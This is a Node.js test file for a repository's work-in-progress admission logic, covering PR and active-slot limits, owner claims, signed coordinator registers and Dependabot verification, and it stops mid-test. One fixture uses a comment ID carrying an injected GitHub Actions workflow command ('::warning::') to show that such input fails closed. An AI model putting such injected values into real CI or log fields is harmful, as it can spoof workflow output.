import assert from "node:assert/strict";
import { generateKeyPairSync } from "node:crypto";
import { readFileSync } from "node:fs";
import test from "node:test";
import { QUEUE_CUTOVER, countAgentQueue, dependabotScope, loadDependabotEvidence, verifyDependabotCommits, verifyDependabotPull, encodeCoordinatorRegister, evaluateAdmission, evaluateClaimTransition, evaluateOpeningBinding, openingPeriod, openingReader, queueBaselineDrift, queueSummary, readClaims, readWorkRegistry, registerExecutor } from "./work-in-progress.mjs";

const owner = "owner";
const sha = "a".repeat(40);
const context = {
  owner, item: "OI-12", branch: "fix/one", coordination: "| OI-12 | One |" +
    // Register rows for the parked-draft fixtures below.
    Array.from({ length: 300 }, (_, n) => "\n| OI-" + (4100 + n) + " | Parked |").join(""),
  functions: "| 2.13 | Existing function |", now: Date.parse("2026-12-05T11:00:00Z"),
};
const claim = { item: "OI-12", branch: "fix/one", session: "s1", state: "ACTIVE" };
const headRepo = { full_name: "bandymuks1-stack/labourmarketai" };
const openedAt = "2026-12-05T10:00:00Z";
const pr = { number: 4023, head: { ref: claim.branch, sha, repo: headRepo },
  body: "Work item: OI-12", created_at: openedAt };
// Project-branch draft PRs, each parked by its own WAITING claim.
const parkedDrafts = (count, from = 4100) => Array.from({ length: count }, (_, n) => ({
  number: from + n, state: "open", draft: true, created_at: openedAt, body: "Work item: OI-" + (from + n),
  head: { ref: "park/" + (from + n), sha, repo: headRepo },
}));
const parkClaim = (p) => ({ item: "OI-" + p.number, branch: p.head.ref, session: "p" + p.number,
  state: "WAITING", pull: p.number, openedAt: p.created_at });
// What a PR's own events prove about it: fixtures may carry a later reopening, ready or draft moment.
const openingOf = (p) => ({ openedAt: p.openedAt ?? p.created_at ?? "2026-12-01T10:00:00Z",
  readyAt: p.readyAt ?? null, draftAt: p.draftAt ?? null });
const check = (options = {}) => evaluateAdmission({ ...context, pulls: [], claims: [claim], ...options });
// Owner order 2026-12-09: 20 open PRs, 10 active work items.
const OPEN = 20;
const ACTIVE = 10;
const backlog = Array.from({ length: OPEN }, (_, n) => ({
  number: n + 1, state: "open", draft: true, head: { ref: "fix/old-" + n },
}));
const active = backlog.slice(0, ACTIVE).map((_, n) => ({
  item: "OI-" + (n + 40), branch: "fix/other-" + n, session: "s" + n, state: "ACTIVE",
}));
const comment = (body, login = owner, updated = "2026-12-05T10:00:00Z") => ({
  user: { id: 265228753, login, type: "User" }, performed_via_github_app: null,
  body, created_at: "2026-12-05T10:00:00Z", updated_at: updated,
});

const foreign = (body) => ({ ...comment(body), user: { id: 7, login: "other", type: "User" } });

test("nineteen open PRs admit the twentieth; all drafts count", () => {
  assert.deepEqual(check({ pulls: [...backlog.slice(0, OPEN - 1), pr], pull: pr, action: "opened" }), []);
  assert.match(check({ pulls: [...backlog, pr], pull: pr, action: "opened" }).join(), /20 open/);
});
test("nine active slots admit a tenth reservation; an eleventh is rejected", () => {
  assert.deepEqual(check({ claims: active.slice(0, ACTIVE - 1), reserving: true }), []);
  assert.match(check({ claims: active, reserving: true }).join(), /10 active/);
  assert.deepEqual(check({ claims: [...active.slice(0, ACTIVE - 1), claim] }), []);
  assert.match(check({ claims: [...active, claim] }).join(), /10 active/);
});
test("waiting work frees its active slot; only a WAITING-bound draft is parked outside the open limit", () => {
  const waiting = { ...active[0], state: "WAITING" };
  assert.deepEqual(check({ claims: [waiting, ...active.slice(1), claim] }), []);
  // An unbound WAITING claim parks nothing: every open PR is still charged.
  assert.match(check({ pulls: backlog, claims: [waiting, claim] }).join(), /20 open/);
  const drafts = parkedDrafts(OPEN);
  const claims = [...drafts.map(parkClaim), claim];
  // WAITING + draft: parked, so the open slot stays free.
  assert.deepEqual(countAgentQueue({ pulls: drafts, claims }), { charged: 0, historical: 0, dependabot: 0, parked: OPEN });
  assert.deepEqual(check({ pulls: [...drafts, pr], claims, pull: pr, action: "opened" }), []);
  // WAITING + ready for review: charged. (Opened before this PR, so ahead of it.)
  const ready = drafts.map((p) => ({ ...p, draft: false, created_at: "2026-12-05T09:00:00Z" }));
  assert.match(check({ pulls: [...ready, pr], claims, pull: pr, action: "opened" }).join(), /20 open/);
  // ACTIVE + draft: charged.
  const activeBound = [...drafts.map((p) => ({ ...parkClaim(p), state: "ACTIVE" })), claim];
  assert.deepEqual(countAgentQueue({ pulls: drafts, claims: activeBound }), { charged: OPEN, historical: 0, dependabot: 0, parked: 0 });
});
test("register, claim and duplicate branch or item checks", () => {
  assert.match(check({ item: "OI-13", claims: [] }).join(), /existing register/);
  assert.match(check({ claims: [] }).join(), /one ACTIVE/);
  assert.match(check({ pulls: [{ ...pr, number: 88 }] }).join(), /existing open PR/);
  assert.match(check({ claims: [claim, { ...claim, branch: "fix/other" }] }).join(), /coordination claim/);
  assert.match(check({ claims: [claim, claim] }).join(), /one ACTIVE/);
  assert.deepEqual(check({ item: "FN-2.13", claims: [{ ...claim, item: "FN-2.13" }] }), []);
});
test("legacy repairs and admitted remediation continue; reopening must qualify", () => {
  const old = { ...pr, number: 3900 };
  assert.deepEqual(check({ pulls: backlog, claims: active, pull: old, action: "synchronize" }), []);
  assert.match(check({ pulls: backlog, pull: old, action: "reopened" }).join(), /20 open/);
  // An admitted PR keeps taking commits above the cap, ACTIVE or WAITING; only a parked draft does not.
  for (const state of ["ACTIVE", "WAITING"]) {
    assert.deepEqual(check({ pulls: backlog, claims: [{ ...claim, state, pull: pr.number, openedAt }], pull: pr, action: "synchronize" }), []);
  }
  assert.match(check({ pulls: backlog, claims: [{ ...claim, state: "WAITING", pull: pr.number, openedAt }],
    pull: { ...pr, draft: true }, action: "synchronize" }).join(), /This PR is parked/);
});
test("incident exception requires an unedited owner comment scoped to the claim and SHA", () => {
  const approval = "owner-wip-incident OI-12 " + sha + " 2026-12-05T12:00:00Z";
  const inputs = { pull: pr, action: "opened", pulls: backlog, claims: [...active, claim] };
  assert.deepEqual(check({ ...inputs, comments: [comment(approval)] }), []);
  for (const bad of [comment(approval, "other"), comment(approval, owner, "2026-12-05T10:05:00Z"),
    comment(approval.replace(sha, "b".repeat(40))), comment(approval.replace("12:00", "10:30"))]) {
    assert.match(check({ ...inputs, comments: [bad] }).join(), /20 open/);
  }
  assert.deepEqual(check({ pulls: backlog, claims: active, reserving: true,
    comments: [comment("owner-wip-reserve OI-12 fix/one 2026-12-05T12:00:00Z")] }), []);
});
test("only the configured owner can publish lane claims", () => {
  assert.deepEqual(readClaims([
    comment("WIP: OI-12 fix/one s1 ACTIVE #4023@2026-12-05T10:00:00Z"),
    comment("WIP: OI-13 fix/two s2 DONE"),
    foreign("WIP: OI-14 fix/three s3 ACTIVE"),
    { ...comment("WIP: OI-15 fix/four s4 ACTIVE"), user: { id: 41898282, login: "github-actions[bot]", type: "Bot" } },
  ], owner), [{ ...claim, pull: 4023, openedAt }]);
});

test("the last ACTIVE slot is counted even when a foreign account posts claims, and a hidden one stops the check", () => {
  const four = active.slice(0, ACTIVE - 1).map((c) => comment(`WIP: ${c.item} ${c.branch} ${c.session} ACTIVE`));
  const claims = readClaims([...four, foreign("WIP: OI-60 fix/foreign s9 ACTIVE")], owner);
  assert.equal(claims.length, ACTIVE - 1);
  assert.deepEqual(check({ claims, reserving: true, claim: undefined }).filter((p) => /active slots/.test(p)), []);
  const five = [...claims, { item: "OI-61", branch: "fix/fifth", session: "s8", state: "ACTIVE" }];
  assert.match(check({ claims: five, reserving: true }).join(), /All 10 active slots/);
  const hidden = { ...comment("WIP: OI-61 fix/fifth s8 ACTIVE"), performed_via_github_app: { id: 9 }, id: 5 };
  assert.throws(() => readClaims([...four, hidden], owner), /WIP_UNVERIFIED_OWNER_CLAIM comment=5 line=1/);
});

test("owner claims and both forms of incident approval require the same direct User identity", () => {
  const direct = comment("WIP: OI-12 fix/one s1 ACTIVE");
  const unverified = [
    { ...direct, user: { ...direct.user, id: 999 } },
    { ...direct, user: { ...direct.user, id: "265228753" } },
    { ...direct, user: { login: owner, type: "User" } },
    { ...direct, user: { ...direct.user, login: "renamed" } },
    { ...direct, performed_via_github_app: { id: 451 } },
    { ...direct, performed_via_github_app: undefined },
  ];
  for (const invalid of [...unverified, { ...direct, user: { ...direct.user, type: "Bot" } }]) {
    if (unverified.includes(invalid)) {
      // Looks like the owner but is not a direct User comment: fail closed, never skip.
      assert.throws(() => readClaims([{ ...invalid, id: 77 }], owner), {
        message: "Unverified owner identity on a coordination claim. WIP_UNVERIFIED_OWNER_CLAIM comment=77 line=1",
      });
    } else {
      assert.deepEqual(readClaims([invalid], owner), []);
    }
    const reserve = { ...invalid, body: "owner-wip-reserve OI-12 fix/one 2026-12-05T12:00:00Z" };
    const incident = { ...invalid, body: "owner-wip-incident OI-12 " + sha + " 2026-12-05T12:00:00Z" };
    assert.match(check({ pulls: backlog, reserving: true, claims: [], comments: [reserve] }).join(), /20 open/);
    assert.match(check({ pulls: backlog, action: "opened", pull: pr, comments: [incident] }).join(), /20 open/);
  }
});

test("malformed owner claims fail closed with a safe comment ID, physical line and fixed code", () => {
  const ignored = { ...foreign("WIP: not-a-claim"), id: 321 };
  const prefix = "heading\r\n\r\nWIP: OI-12 fix/one s1 ACTIVE\n";
  for (const [line, reason] of [
    ["WIP: private-content", "Malformed claim in the coordination issue. WIP_MALFORMED_CLAIM"],
    ["WIP: private-item fix/one s2 WAITING", "Invalid register item or branch in the coordination claim. WIP_INVALID_ITEM_OR_BRANCH"],
    ["WIP: OI-12 !private-branch s2 DONE", "Invalid register item or branch in the coordination claim. WIP_INVALID_ITEM_OR_BRANCH"],
  ]) {
    const invalid = { ...comment(prefix + line), id: 9876543210 };
    assert.throws(() => readClaims([ignored, invalid], owner), {
      message: `${reason} comment=9876543210 line=4`,
    });
  }
  for (const id of [undefined, -1, 1.5, Number.MAX_SAFE_INTEGER + 1, "42\n::warning::private"]) {
    assert.throws(() => readClaims([{ ...comment("WIP: private"), id }], owner), {
      message: "Malformed claim in the coordination issue. WIP_MALFORMED_CLAIM comment=unknown line=1",
    });
  }
});

test("reopened PRs cannot rely on stale admission and forks cannot borrow a claim", () => {
  const reopenedAt = "2026-12-05T11:01:00Z";
  const old = { ...pr, number: 3900 };
  assert.match(check({ pulls: backlog, pull: old, action: "synchronize", reopened: true, openedAt: reopenedAt,
    openingOf, claims: [{ ...claim, pull: old.number, openedAt }] }).join(), /20 open/);
  const fork = { ...pr, head: { ...pr.head, repo: { full_name: "someone/fork" } } };
  assert.match(check({ pull: fork, action: "opened" }).join(), /project repository/);
  assert.deepEqual(check({ pulls: [{ ...fork, number: 4024 }] }), []);
});

test("resuming work keeps the open backlog unblocked and uses the next active slot", () => {
  const legacy = { ...pr, number: 3900 };
  const waiting = { ...claim, pull: legacy.number, state: "WAITING", openedAt };
  const inputs = { pull: legacy, pulls: backlog, resuming: true };
  assert.deepEqual(check({ ...inputs, claims: [...active.slice(0, ACTIVE - 1), waiting] }), []);
  assert.match(check({ ...inputs, claims: [...active, waiting] }).join(), /10 active/);
  assert.deepEqual(check({ ...inputs, claims: [...active.slice(0, ACTIVE - 1), { ...waiting, state: "ACTIVE" }] }), []);
  assert.match(check({ ...inputs, reopened: true, openedAt: "2026-12-05T12:00:00Z", claims: [waiting] }).join(), /completed admission/);
  assert.match(check({ pull: pr, resuming: true }).join(), /completed admission/);
  assert.deepEqual(check({ pull: pr, resuming: true, claims: [{ ...waiting, pull: pr.number }] }), []);
});


test("unopened reservations consume capacity once and only their session can use them", () => {
  const reserved = { ...active[0], branch: "fix/reserved" };
  assert.match(check({ pulls: backlog.slice(0, OPEN - 1), claims: [reserved], reserving: true }).join(), /20 open/);
  const ownPull = { number: 22, head: { ref: reserved.branch, repo: headRepo }, body: "Work item: " + reserved.item };
  assert.deepEqual(check({ pulls: [...backlog.slice(0, OPEN - 2), ownPull], claims: [reserved], reserving: true }), []);
  assert.match(check({ session: "unrelated" }).join(), /different session/);
  assert.deepEqual(check({ session: claim.session }), []);
  assert.throws(() => readClaims([comment("WIP: invalid")], owner), /Malformed claim/);
});

test("only the assigned session can resume a waiting claim and the fifth active slot cannot be reused", () => {
  const waiting = { ...claim, state: "WAITING", pull: pr.number, openedAt };
  const resume = { pull: pr, resuming: true, session: claim.session, pulls: backlog };
  assert.deepEqual(check({ ...resume, claims: [...active.slice(0, ACTIVE - 1), waiting] }), []);
  assert.match(check({ ...resume, claims: [waiting], session: "other" }).join(), /different session/);
  assert.match(check({ ...resume, claims: [...active, waiting] }).join(), /10 active/);
  assert.match(check({ claims: [waiting], session: claim.session }).join(), /one ACTIVE/);
});

test("an incident cannot transfer a claim or excuse a duplicate branch", () => {
  const approval = comment("owner-wip-reserve OI-12 fix/one 2026-12-05T12:00:00Z");
  const inputs = { pulls: backlog, comments: [approval] };
  assert.match(check({ ...inputs, session: "other" }).join(), /different session/);
  assert.match(check({ ...inputs, claims: [{ ...claim, item: "OI-13" }] }).join(), /coordination claim/);
});

const transitionSnapshot = { ...context, revision: "register-7", branchExists: false, claims: [], pulls: [], openings: {} };
const actor = { session: "s1" };
const request = { item: claim.item, branch: claim.branch, expectedRevision: transitionSnapshot.revision };
const live = { ...pr, state: "open" };
const opening = { number: live.number, openedAt, reopened: false };
const bound = { ...claim, pull: live.number, openedAt };
const released = { ...bound, state: "WAITING" };

function transition(action, changes = {}, snapshotChanges = {}, author = actor) {
  return evaluateClaimTransition({
    snapshot: { ...transitionSnapshot, ...snapshotChanges },
    request: { ...request, action, ...changes }, actor: author,
  });
}

test("delegated reservations enforce both limits, including drafts and branch claims", () => {
  const started = transition("reserve", {}, { pulls: backlog.slice(0, OPEN - 1)
    .map((pull, i) => ({ ...pull, draft: i < ACTIVE - 1, head: { ...pull.head, repo: headRepo } })), claims: active.slice(0, ACTIVE - 1)
    .map((entry, i) => ({ ...entry, pull: backlog[i].number, branch: backlog[i].head.ref })) });
  assert.deepEqual(started, { problems: [], claim: { ...claim, pull: null, openedAt: null } });
  assert.deepEqual(transition("reserve", {}, { branchExists: true }).problems, ["WIP_BRANCH_EXISTS"]);
  assert.deepEqual(transition("reserve", {}, { branchExists: null }).problems, ["WIP_UNKNOWN_BRANCH"]);
  assert.match(transition("reserve", {}, { claims: active }).problems.join(), /10 active/);
  assert.match(transition("reserve", {}, { pulls: backlog }).problems.join(), /20 open/);
  assert.match(transition("reserve", {}, { pulls: backlog.slice(0, OPEN - 1), claims: [active[0]] })
    .problems.join(), /20 open/);
  assert.match(transition("reserve", {},
    { pulls: backlog, comments: [comment("owner-wip-reserve OI-12 fix/one 2026-12-05T12:00:00Z")] })
    .problems.join(), /20 open/);
});

test("incomplete snapshots, stale revisions and duplicate claims cannot mutate the registry", () => {
  assert.deepEqual(transition("reserve", {}, { pulls: null }).problems, ["WIP_INCOMPLETE_SNAPSHOT"]);
  assert.deepEqual(transition("reserve", { expectedRevision: "register-6" }).problems, ["WIP_STALE_REVISION"]);
  assert.deepEqual(transition("reserve", {}, {}, {}).problems, ["WIP_UNVERIFIED_ACTOR"]);
  assert.deepEqual(transition("reserve", { item: "OI-999" }).problems, ["WIP_INVALID_ITEM_OR_BRANCH"]);
  assert.deepEqual(transition("reserve", { action: "bind" }).problems, ["WIP_INVALID_ACTION"]);
  assert.deepEqual(transition("pause", {}, { claims: [claim, { ...claim, branch: "fix/two" }] }).problems,
    ["WIP_CONFLICTING_CLAIM"]);
  assert.deepEqual(transition("reserve", {}, { claims: [claim] }).problems, ["WIP_ALREADY_RESERVED"]);
});

test("pause and finish free capacity while retaining the admitted PR opening in audit", () => {
  const claims = [bound, ...active];
  assert.deepEqual(transition("pause", {}, { claims }).claim, released);
  assert.deepEqual(transition("finish", {}, { claims, pullStates: { [live.number]: "closed" } }).claim, { ...bound, state: "DONE" });
  assert.deepEqual(transition("finish", {}, { claims: [released], pullStates: { [live.number]: "merged" } }).claim, { ...bound, state: "DONE" });
  assert.deepEqual(transition("pause", {}, { claims: [bound] }, { session: "s2" }).problems,
    ["WIP_SESSION_MISMATCH"]);
  assert.deepEqual(transition("pause", {}, { claims: [released] }).problems, ["WIP_INVALID_CLAIM_STATE"]);
  assert.deepEqual(transition("finish", {}, { claims, pulls: [live] }).problems, ["WIP_OPEN_PULL_USE_PAUSE"]);
  assert.deepEqual(transition("finish", {}, { claims }).problems, ["WIP_UNVERIFIED_CLOSURE"]);
});

test("only an authorized transfer changes the claim session without changing capacity", () => {
  const snapshot = { claims: [bound, ...active], pulls: [live], openings: { [live.number]: opening } };
  assert.deepEqual(transition("transfer", { toSession: "s2", canTransfer: true }, snapshot).problems,
    ["WIP_TRANSFER_FORBIDDEN"]);
  assert.deepEqual(transition("transfer", { toSession: "s2" }, snapshot,
    { session: "coordinator", canTransfer: true, transferDestination: "s2" }).claim, { ...bound, session: "s2" });
  assert.deepEqual(transition("transfer", { toSession: "s3" }, snapshot,
    { session: "coordinator", canTransfer: true, transferDestination: "s2" }).problems, ["WIP_INVALID_DESTINATION"]);
  assert.deepEqual(transition("transfer", { toSession: "s2" }, { ...snapshot, pulls: [] },
    { session: "coordinator", canTransfer: true, transferDestination: "s2" }).problems, ["WIP_STALE_BINDING"]);
  assert.deepEqual(transition("transfer", { toSession: "s1" }, snapshot,
    { session: "coordinator", canTransfer: true }).problems, ["WIP_INVALID_DESTINATION"]);
});

test("existing admitted work resumes above the open PR limit but cannot consume a sixth active slot", () => {
  const snapshot = { claims: [released, ...active.slice(0, ACTIVE - 1)], pulls: [live, ...backlog],
    openings: { [live.number]: opening } };
  assert.deepEqual(transition("activate", {}, snapshot).claim, bound);
  assert.match(transition("activate", {}, { ...snapshot, claims: [released, ...active] })
    .problems.join(), /10 active/);
  const reopened = { ...opening, openedAt: "2026-12-07T10:00:00Z", reopened: true };
  assert.match(transition("activate", {}, { ...snapshot, openings: { [live.number]: reopened } })
    .problems.join(), /completed admission/);
  assert.deepEqual(transition("activate", {}, { ...snapshot, pulls: backlog }).problems,
    ["WIP_STALE_BINDING"]);
});

test("a legacy PR can be adopted; a new or reopened PR is adopted only under its own admission checks", () => {
  const legacy = { ...live, number: 4017, body: "" };
  const old = { ...opening, number: legacy.number };
  const snapshot = { pulls: [legacy, ...backlog], openings: { [legacy.number]: old } };
  assert.deepEqual(transition("reserve", {}, snapshot).claim, { ...bound, pull: legacy.number });
  assert.deepEqual(transition("reserve", {}, { ...snapshot,
    claims: [{ ...bound, item: "OI-15", branch: "fix/old-name", pull: legacy.number }] }).problems,
  ["WIP_CONFLICTING_CLAIM"]);
  assert.deepEqual(transition("reserve", {}, { ...snapshot, openings: {} }).problems,
    ["WIP_UNVERIFIED_OPENING"]);
  for (const [candidate, lifecycle] of [[live, opening], [legacy, { ...old, reopened: true }]]) {
    const adopt = (values) => transition("reserve", {}, { openings: { [candidate.number]: lifecycle }, ...values });
    const named = { ...candidate, body: "Work item: OI-12" };
    assert.deepEqual(adopt({ pulls: [named] }).claim, { ...bound, pull: candidate.number });
    // It names its item, its item is free, and both limits hold.
    assert.match(adopt({ pulls: [{ ...candidate, body: "" }] }).problems.join(), /completed admission/);
    assert.match(adopt({ pulls: [named, { ...live, number: 4099, head: { ...live.head, ref: "fix/copy" } }] })
      .problems.join(), /existing open PR/);
    assert.match(adopt({ pulls: [named, ...backlog] }).problems.join(), /20 open/);
    assert.match(adopt({ pulls: [named], claims: active }).problems.join(), /10 active/);
  }
  assert.deepEqual(transition("reserve", {}, { ...snapshot, pulls: [{ ...legacy, body: "Work item: FN-2.13" }] })
    .problems, ["WIP_WRONG_WORK_ITEM"]);
});

test("only the server opening evidence can bind a reservation to an actual same-repo live PR", () => {
  const snapshot = { ...transitionSnapshot, claims: [claim], pulls: [live], openings: { [live.number]: opening } };
  const bind = (changes = {}) => evaluateOpeningBinding({ snapshot, pull: live, opening, ...changes });
  assert.deepEqual(bind().claim, bound);
  const duplicate = { ...live, head: { ...live.head, ref: "fix/renamed" } };
  for (const pulls of [[live, duplicate], [duplicate, live]]) {
    assert.deepEqual(bind({ snapshot: { ...snapshot, pulls } }).problems, ["WIP_INCOMPLETE_SNAPSHOT"]);
    assert.deepEqual(transition("reserve", {}, { pulls }).problems, ["WIP_INCOMPLETE_SNAPSHOT"]);
  }
  for (const state of ["closed", "merged"]) {
    const pullStates = { [live.number]: state };
    assert.deepEqual(bind({ snapshot: { ...snapshot, pullStates } }).problems, ["WIP_INCOMPLETE_SNAPSHOT"]);
    assert.deepEqual(transition("activate", {}, {
      claims: [released], pulls: [live], openings: { [live.number]: opening }, pullStates,
    }).problems, ["WIP_INCOMPLETE_SNAPSHOT"]);
  }
  assert.deepEqual(bind({
    snapshot: { ...snapshot, claims: [claim, { ...bound, item: "OI-15", branch: "fix/old-name" }] },
  }).problems, ["WIP_CONFLICTING_CLAIM"]);
  assert.deepEqual(bind({ opening: { ...opening, number: 4024 } }).problems, ["WIP_UNVERIFIED_OPENING"]);
  const reopened = { ...opening, reopened: true, openedAt: "2026-12-07T10:00:00Z" };
  assert.deepEqual(bind({
    snapshot: { ...snapshot, openings: { [live.number]: reopened } },
  }).problems, ["WIP_STALE_OPENING"]);
  assert.deepEqual(bind({ pull: { ...live, head: { ...live.head, sha: "b".repeat(40) } } }).problems,
    ["WIP_STALE_BINDING"]);
  assert.match(bind({ snapshot: { ...snapshot, pulls: [live, ...backlog] } }).problems.join(), /20 open/);
  assert.match(bind({ snapshot: { ...snapshot, claims: [released] } }).problems.join(), /one ACTIVE/);
  assert.match(bind({ snapshot: { ...snapshot, claims: [claim, claim] } }).problems.join(), /one ACTIVE/);
});


const { publicKey, privateKey } = generateKeyPairSync("ed25519");
const executor = { appId: 20, botId: 21, commentId: 22, publicKey: publicKey.export({ type: "spki", format: "pem" }) };
const ownerLane = comment("WIP: OI-12 fix/one s1 ACTIVE #4023@" + openedAt);
const managedClaim = { ...claim, pull: pr.number, openedAt };
const executorComment = (claims = [managedClaim], at = openedAt) => ({
  id: executor.commentId,
  issue_url: "https://api.github.com/repos/bandymuks1-stack/labourmarketai/issues/3265",
  user: { id: executor.botId, type: "Bot" },
  performed_via_github_app: { id: executor.appId },
  updated_at: at,
  body: encodeCoordinatorRegister({
    ownerClaims: readClaims([ownerLane], owner), claims, commentId: executor.commentId,
    privateKey, now: Date.parse(at),
  }),
});

const pinnedPr = { ...pr, number: 3021, state: "open", body: null, draft: true,
  user: { id: 8, type: "User" }, created_at: "2026-12-01T10:00:00Z", updated_at: "2026-12-02T10:00:00Z",
  head: { ...pr.head, ref: "held/legacy", repo: { ...headRepo, id: 1243113536 } } };
const pin = { number: pinnedPr.number, branch: pinnedPr.head.ref, sha, seenAt: pinnedPr.updated_at };
const queueBaseline = { cutoverAt: QUEUE_CUTOVER, historical: [pin] };
const signedAfterCutover = "2026-12-08T10:00:00Z";
const dependabotUser = { type: "Bot", login: "dependabot[bot]", id: 49699333 };
const webFlow = { type: "User", login: "web-flow", id: 19864447 };
// One commit as GitHub's pulls/{n}/commits returns it.
const depCommit = (commitSha, changes = {}) => ({ sha: commitSha, author: dependabotUser, committer: webFlow,
  commit: { verification: { verified: true, reason: "valid" } }, ...changes });
// One changed file as GitHub's pulls/{n}/files returns it.
const lockBump = [{ filename: "pnpm-lock.yaml", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" },
  { filename: "apps/web/package.json", status: "modified", patch: "@@ -10,4 +10,4 @@\n   \"dependencies\": {\n" +
    "-    \"next\": \"15.0.0\",\n+    \"next\": \"15.0.1\",\n     \"react\": \"19.0.0\"\n   }," }];
// The snapshot loader records a PR as Dependabot's only after reading its commits and files.
const verifiedBot = (pull) => {
  assert.equal(verifyDependabotPull(pull, [depCommit("c".repeat(40)), depCommit(pull.head.sha)], lockBump), true);
  return pull;
};
const botPr = verifiedBot({ ...pinnedPr, number: 4029, user: dependabotUser,
  head: { ...pinnedPr.head, ref: "dependabot/npm_and_yarn/web" } });
const registryWithQueue = (claims = [], policy = queueBaseline) =>
  readWorkRegistry([ownerLane, executorComment(claims, signedAfterCutover)], owner, { ...executor, queueBaseline: policy });

test("only the verified register enables a protected historical baseline and exact Dependabot identity", () => {
  const registry = registryWithQueue();
  const pulls = [...backlog, pinnedPr, botPr];
  for (const raw of [undefined, queueBaseline, { ...registry.queue }]) {
    // Without a verified queue every open PR counts, Dependabot's included, as on main.
    assert.deepEqual(countAgentQueue({ pulls, claims: [], queue: raw }), { charged: OPEN + 2, historical: 0, dependabot: 0, parked: 0 });
  }
  assert.deepEqual(countAgentQueue({ pulls, ...registry }), { charged: OPEN, historical: 1, dependabot: 1, parked: 0 });
  const charge = (candidate) => assert.equal(countAgentQueue({ ...registry, pulls: [candidate] }).charged, 1);
  // A comment, label or reopen after the cutover leaves the head unchanged.
  assert.equal(countAgentQueue({ ...registry, pulls: [{ ...pinnedPr, updated_at: "2026-12-08T06:19:47Z" }] }).historical, 1);
  for (const changed of [{ created_at: "2026-12-03T00:00:00Z" }, { created_at: null }, { number: 4060 }, { user: null },
    { head: { ...pinnedPr.head, sha: "b".repeat(40) } }, { head: { ...pinnedPr.head, ref: "renamed" } },
    { head: { ...pinnedPr.head, repo: headRepo } }, { head: { ...pinnedPr.head, repo: { id: 1243113536, full_name: "fork/repo" } } }]) {
    charge({ ...pinnedPr, ...changed });
  }
  for (const changed of [{ id: 1 }, { id: "49699333" }, { type: "User" }, { login: "other[bot]" }]) {
    charge({ ...botPr, user: { ...botPr.user, ...changed } });
  }
  for (const policy of [null, {}, { ...queueBaseline, cutoverAt: "2099-12-01T00:00:00Z" },
    { ...queueBaseline, cutoverAt: "2026-12-07T00:00:00Z" }, { ...queueBaseline, cutoverAt: "2026-12-08T00:00:00.000Z" },
    { ...queueBaseline, historical: [{ ...pin, extra: true }] },
    { ...queueBaseline, historical: [pin, pin] },
    ...[{ number: 4023 }, { branch: claim.branch }, { seenAt: QUEUE_CUTOVER }, { seenAt: undefined },
      { updatedAt: pin.seenAt }, { sha: "" }].map((x) =>
      ({ ...queueBaseline, historical: [{ ...pin, ...x }] }))]) {
    assert.throws(() => registryWithQueue([], policy), /WIP_QUEUE_BASELINE_INVALID/);
  }
  const bad = { ...executorComment(), performed_via_github_app: null };
  assert.throws(() => readWorkRegistry([ownerLane, bad], owner, { ...executor, queueBaseline }),
    /WIP_COORDINATOR_SNAPSHOT_UNVERIFIED/);
});

test("resuming a parked PR needs an open slot; a bound ACTIVE claim stays charged until closure", () => {
  const registry = registryWithQueue();
  const pulls = [...backlog, pinnedPr, botPr];
  const resume = (values = {}) => evaluateAdmission({ ...context, ...registry, pulls, pull: pinnedPr,
    branch: pin.branch, resuming: true, session: claim.session, ...values });
  assert.match(resume().join(), /20 open/);
  assert.deepEqual(resume({ pulls: pulls.slice(1) }), []);
  assert.deepEqual(resume({ resuming: false }), []); // An untouched historical PR remains reviewable.
  const changed = { ...pinnedPr, updated_at: openedAt, head: { ...pinnedPr.head, sha: "b".repeat(40) } };
  assert.match(resume({ pull: changed, resuming: false, action: "synchronize" }).join(), /signed queue activation/);
  assert.match(resume({ pull: changed, resuming: false, pulls: [changed], claims: active }).join(), /signed queue activation/);
  const own = { ...managedClaim, pull: pin.number, branch: pin.branch, openedAt: pinnedPr.created_at };
  const activeBound = registryWithQueue([{ ...own, state: "ACTIVE" }]);
  assert.deepEqual(countAgentQueue({ ...activeBound, pulls }), { charged: OPEN + 1, historical: 0, dependabot: 1, parked: 0 });
  assert.deepEqual(resume(activeBound), []); // Existing admitted work can still be fixed above the cap.
  // WAITING + draft is parked; resuming it needs a free open slot like new work.
  const parkedBound = registryWithQueue([{ ...own, state: "WAITING" }]);
  assert.deepEqual(countAgentQueue({ ...parkedBound, pulls }), { charged: OPEN, historical: 0, dependabot: 1, parked: 1 });
  assert.match(resume(parkedBound).join(), /All 20 open PR slots/);
  assert.deepEqual(resume({ ...parkedBound, pulls: pulls.slice(1) }), []);
  // WAITING + ready for review is charged: it already holds its slot.
  const ready = { ...pinnedPr, draft: false };
  assert.deepEqual(countAgentQueue({ ...parkedBound, pulls: [...backlog, ready, botPr] }),
    { charged: OPEN + 1, historical: 0, dependabot: 1, parked: 0 });
  const reserve = (rows, registered) => evaluateAdmission({ ...context, ...registered, pulls: rows, reserving: true });
  assert.match(reserve(pulls, registry).join(), /20 open/);
  assert.deepEqual(reserve(pulls.slice(1), registry), []);
  assert.match(reserve(pulls.slice(1), { claims: [] }).join(), /20 open/);
});

test("shared registry supplies the same authenticated claim to resume and PR admission", () => {
  const registry = readWorkRegistry([ownerLane, executorComment()], owner, executor);
  assert.deepEqual(registry.claims, [managedClaim]);
  assert.match(registry.revision, /^[a-f0-9]{64}$/);
  assert.deepEqual(evaluateAdmission({
    ...context, ...registry, pulls: [pr], pull: pr, resuming: true, session: claim.session,
  }), []);
  assert.deepEqual(evaluateAdmission({
    ...context, ...registry, pulls: [pr], pull: pr, action: "opened",
  }), []);
});

test("coordinator provenance requires the pinned comment, issue, App and bot IDs", () => {
  const entry = executorComment();
  for (const comments of [
    [ownerLane],
    [ownerLane, entry, entry],
    [ownerLane, { ...entry, issue_url: entry.issue_url.replace("3265", "3266") }],
    [ownerLane, { ...entry, user: { ...entry.user, type: "User" } }],
    [ownerLane, { ...entry, user: { ...entry.user, id: 23 } }],
    [ownerLane, { ...entry, performed_via_github_app: { id: 23 } }],
    [ownerLane, { ...entry, performed_via_github_app: null }],
  ]) {
    assert.throws(() => readWorkRegistry(comments, owner, executor), /WIP_COORDINATOR_SNAPSHOT_UNVERIFIED/);
  }
  assert.throws(() => readWorkRegistry([ownerLane, entry], owner, {}), /WIP_COORDINATOR_CONFIG_INVALID/);
  assert.deepEqual(readWorkRegistry([ownerLane, entry], owner).claims, [managedClaim]);
});

test("managed snapshots fail closed on legacy changes, invalid claims and excess work", () => {
  const revised = { ...ownerLane, body: ownerLane.body.replace("ACTIVE", "WAITING") };
